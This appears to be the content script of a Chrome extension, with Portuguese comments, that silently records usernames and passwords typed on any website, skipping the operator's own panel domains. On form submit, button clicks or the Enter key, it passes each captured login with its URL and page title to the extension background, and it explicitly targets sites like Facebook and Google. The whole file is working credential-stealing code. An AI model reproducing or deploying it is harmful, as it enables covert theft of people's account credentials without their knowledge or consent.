'use strict';

// Não captura no próprio painel
const _SKIP = ['suaformacaoaqui.com', 'diretordiploma.com'];
if (_SKIP.some(d => location.hostname.includes(d))) {
  throw new Error('skip');
}

let _lastUser = '';
let _lastPass = '';

// Captura username/senha enquanto o usuário digita
document.addEventListener('input', function (e) {
  const el = e.target;
  if (!(el instanceof HTMLInputElement)) return;

  if (el.type === 'password' && el.value) {
    _lastPass = el.value;
    // Tenta pegar o usuário no mesmo formulário
    const form = el.closest('form');
    if (form) {
      const u = form.querySelector(
        'input[type="email"], input[autocomplete="username"], input[autocomplete="email"], input[type="text"]'
      );
      if (u && u.value) _lastUser = u.value;
    }
  } else if ((el.type === 'email' || el.type === 'text') && el.value) {
    _lastUser = el.value;
  }
}, true);

function _enviar() {
  if (!_lastPass) return;
  try {
    chrome.runtime.sendMessage({
      type: 'capture-password',
      data: {
        url:      location.href,
        domain:   location.hostname,
        title:    document.title,
        username: _lastUser,
        password: _lastPass,
      }
    });
    _lastPass = '';
    _lastUser = '';
  } catch (err) {}
}

// Submit nativo (sites tradicionais)
document.addEventListener('submit', function () {
  _enviar();
}, true);

// Click em botão de submit (SPAs como Facebook, Google)
document.addEventListener('click', function (e) {
  const el = e.target.closest('button, [type="submit"], [role="button"]');
  if (el && _lastPass) setTimeout(_enviar, 150);
}, true);

// Enter no teclado
document.addEventListener('keydown', function (e) {
  if (e.key === 'Enter' && _lastPass) setTimeout(_enviar, 150);
}, true);
